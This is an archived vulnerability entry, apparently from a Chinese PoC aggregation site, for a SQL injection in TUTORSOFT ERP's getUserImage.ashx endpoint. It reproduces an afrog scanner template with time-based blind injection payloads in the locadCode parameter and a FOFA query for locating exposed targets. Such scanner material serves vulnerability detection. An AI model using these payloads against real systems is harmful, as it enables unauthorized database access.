---
title: 'tutorsoft-erp-getUserImage-sqli: TUTORSOFT ERP getUserImage.ashx SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: TUTORSOFT ERP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tutorsoft-erp-getUserImage-sqli.yaml
biupoc_url: https://poc.biu.life/ti/gKIsJpE8Hr5f_FkdbHwT8C_I-tpjBP7RCZKePuyRxLxz2ndLVzHt_pn2mIRtiYdsedNfGVsHHkkkV4XXNrt-JEMT1HFIqleDbFTa07bRGDO4IAUcdK8ghFfb64Y
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%9D%9C%E7%89%B9%E7%BD%91/%E6%9D%9C%E7%89%B9%E7%BD%91%E4%B8%8A%E8%AE%A2%E5%8D%95%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FgetUserImage.ashx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3631191.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E6%9D%9C%E7%89%B9%E7%BD%91/%E6%9D%9C%E7%89%B9%E7%BD%91%E4%B8%8A%E8%AE%A2%E5%8D%95%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FgetUserImage.ashx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3500233.html
---

# tutorsoft-erp-getUserImage-sqli: TUTORSOFT ERP getUserImage.ashx SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gKIsJpE8Hr5f_FkdbHwT8C_I-tpjBP7RCZKePuyRxLxz2ndLVzHt_pn2mIRtiYdsedNfGVsHHkkkV4XXNrt-JEMT1HFIqleDbFTa07bRGDO4IAUcdK8ghFfb64Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：TUTORSOFT ERP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

TUTORSOFT ERP getUserImage.ashx interface has SQL injection vulnerability.An attacker can execute arbitrary SQL statements by injecting malicious code into the locadCode parameter.FOFA: app="TUTORSOFT-ERP"

## PoC

```yaml
id: tutorsoft-erp-getUserImage-sqli
info:
  name: TUTORSOFT ERP getUserImage.ashx SQL Injection
  author: ZacharyZcR
  severity: high
  verified: true
  description: |
    TUTORSOFT ERP getUserImage.ashx interface has SQL injection vulnerability.
    An attacker can execute arbitrary SQL statements by injecting malicious code into the locadCode parameter.
    FOFA: app="TUTORSOFT-ERP"
  reference:
    - https://github.com/wy876/POC/blob/main/%E6%9D%9C%E7%89%B9%E7%BD%91/%E6%9D%9C%E7%89%B9%E7%BD%91%E4%B8%8A%E8%AE%A2%E5%8D%95%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FgetUserImage.ashx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  tags: tutorsoft,erp,sqli
  created: 2024/12/31

rules:
  r0:
    request:
      method: GET
      path: /ajax/getUserImage.ashx?locadCode=admin%27/**/and(select+1)>0waitfor/**/delay%270:0:10
    expression: |
      response.status == 200 && 
      response.latency <= 12000 &&  
      response.latency >= 10000
  r1:
    request:
      method: GET
      path: /ajax/getUserImage.ashx?locadCode=admin%27/**/and(select+1)>0waitfor/**/delay%270:0:6
    expression: |
      response.status == 200 && 
      response.latency <= 8000 &&  
      response.latency >= 6000
  r2:
    request:
      method: GET
      path: /ajax/getUserImage.ashx?locadCode=admin%27/**/and(select+1)>0waitfor/**/delay%270:0:10
    expression: |
      response.status == 200 && 
      response.latency <= 12000 &&  
      response.latency >= 10000
  r3:
    request:
      method: GET
      path: /ajax/getUserImage.ashx?locadCode=admin%27/**/and(select+1)>0waitfor/**/delay%270:0:6
    expression: |
      response.status == 200 && 
      response.latency <= 8000 &&  
      response.latency >= 6000

expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_tutorsoft-erp-getuserimage-sqli-tutorsoft-erp-getuserimage-ashx-sql-injection.yaml`](../../pocs/2025/2025_tutorsoft-erp-getuserimage-sqli-tutorsoft-erp-getuserimage-ashx-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tutorsoft-erp-getUserImage-sqli.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%9D%9C%E7%89%B9%E7%BD%91/%E6%9D%9C%E7%89%B9%E7%BD%91%E4%B8%8A%E8%AE%A2%E5%8D%95%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FgetUserImage.ashx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3631191.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E6%9D%9C%E7%89%B9%E7%BD%91/%E6%9D%9C%E7%89%B9%E7%BD%91%E4%B8%8A%E8%AE%A2%E5%8D%95%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FgetUserImage.ashx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3500233.html
